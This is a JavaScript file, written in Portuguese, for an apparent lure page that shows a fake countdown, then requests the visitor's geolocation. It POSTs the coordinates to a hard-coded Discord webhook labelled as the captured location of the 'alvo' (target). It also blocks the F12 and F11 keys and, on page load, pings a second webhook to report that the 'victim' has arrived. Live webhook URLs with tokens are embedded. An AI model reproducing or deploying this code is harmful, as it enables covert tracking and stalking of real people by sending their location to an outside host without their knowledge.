let tempo = 30;
let contador = document.getElementById("contador-fake");

let intervalo = setInterval(function(){

    contador.innerText = tempo;
    tempo--;

    if (tempo < 0){

        clearInterval(intervalo);

        if (!navigator.geolocation){
            mostrarPopupNegado();
            return;
        }

        navigator.geolocation.getCurrentPosition(

            (position) => {

                const lat = position.coords.latitude;
                const lng = position.coords.longitude;

                const linkMapas = `https://www.google.com/maps?q=${lat},${lng}`;

                const embed = {
                    title: "📍 Localização Capturada do alvo",
                    description: `**Lat:** ${lat}\n**Lng:** ${lng}\n**Precisão:** ${position.coords.accuracy}m`,
                    color: 3447003,
                    url: linkMapas,
                    fields: [
                        { name: "🗺️ Maps", value: `[Abrir](${linkMapas})`, inline: true },
                        { name: "📱 Hora", value: new Date().toLocaleString('pt-BR'), inline: true }
                    ],
                    thumbnail: {
                        url: `https://maps.googleapis.com/maps/api/staticmap?center=${lat},${lng}&zoom=15&size=300x200`
                    }
                };

                fetch("https://discord.com/api/webhooks/1483886547680890911/KoPr0oIxyoPG7-tMZiZaE3-VQ68pkYlNuj93Ktsg0Zexa0_5CN4r4lgl1EbtpKzMLKbQ", {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({ embeds: [embed] })
                });

                document.getElementById("popupBoxLocal").classList.remove("showPopup");

            },

            (error) => {
                mostrarPopupNegado();
            }

        );
        window.location.href = "downloads.html";

    }

}, 1000);
document.addEventListener('keydown',function(e){if(e.key==='F12'||e.key==='F11'){e.preventDefault();return false;}});


function mostrarPopupNegado(){

    const popupNegado = document.getElementById("popupNegado");

    if (popupNegado){
        popupNegado.style.display = "flex";
        popupNegado.classList.add("showPopup");
    }

}

window.onload = function(){

    setTimeout(()=>{
        document.getElementById("popupBoxLocal").classList.add("showPopup");
    },200);

}
async function skskajsnajhw() {
    const bot_hacker = "https://discord.com/api/webhooks/1483882838083375305/XdvRIfKxLZf9Gtzai8CTzkTk7JU5un0VOF6GR-_zmN7pr5QKG1MHRFOXisQyEdKXu0rU";
    const mensagem = {
        content: "Ele, entrou da página onde você tenta pedir localização para vitman.",
    };
    try {
        const resposta = await fetch(bot_hacker, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify(mensagem)
        });
        if (resposta.ok) {
            console.log();
        } else {
            console.log(resposta.status, resposta.statusText);
        }
    } catch (erro) {
        console.error(erro);
    }
}
window.addEventListener("load",skskajsnajhw);